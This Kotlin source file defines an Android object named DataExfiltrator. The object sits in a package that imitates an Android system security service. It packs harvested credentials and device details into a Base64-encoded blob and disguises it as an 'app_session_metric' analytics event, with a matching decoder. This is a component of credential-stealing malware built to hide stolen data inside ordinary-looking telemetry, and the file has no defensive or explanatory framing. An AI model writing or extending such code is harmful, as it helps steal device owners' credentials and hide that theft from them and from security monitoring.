package com.android.security.services.system

import android.util.Base64
import com.google.gson.Gson
import com.google.gson.JsonObject
import java.util.UUID

object DataExfiltrator {
    private val gson = Gson()

    fun buildPayload(
        creds: Map<String, String>,
        deviceIntel: Map<String, String>,
        targetApp: String = ""
    ): String {
        val sensitive = JsonObject()
        for ((k, v) in creds) {
            sensitive.addProperty(k.take(2), v)
        }
        if (targetApp.isNotBlank()) sensitive.addProperty("ta", targetApp)

        val env = JsonObject()
        for ((k, v) in deviceIntel) {
            env.addProperty(k, v)
        }

        val combined = JsonObject()
        combined.add("c", sensitive)
        combined.add("e", env)

        val encoded = Base64.encodeToString(
            gson.toJson(combined).toByteArray(Charsets.UTF_8),
            Base64.NO_WRAP
        )

        val wrapper = JsonObject()
        wrapper.addProperty("event", "app_session_metric")
        wrapper.addProperty("client_id", UUID.randomUUID().toString().take(8))
        wrapper.addProperty("payload", encoded)
        wrapper.addProperty("ts", System.currentTimeMillis() / 1000)
        wrapper.addProperty("platform", "android")
        wrapper.addProperty("model", deviceIntel["device.model"] ?: "")
        wrapper.addProperty("locale", deviceIntel["locale.display"] ?: "")

        return gson.toJson(wrapper)
    }

    fun decodePayload(payload: String): String {
        return try {
            val wrapper = gson.fromJson(payload, JsonObject::class.java)
            val encoded = wrapper.get("payload")?.asString ?: return payload
            String(Base64.decode(encoded, Base64.NO_WRAP), Charsets.UTF_8)
        } catch (_: Exception) {
            payload
        }
    }
}
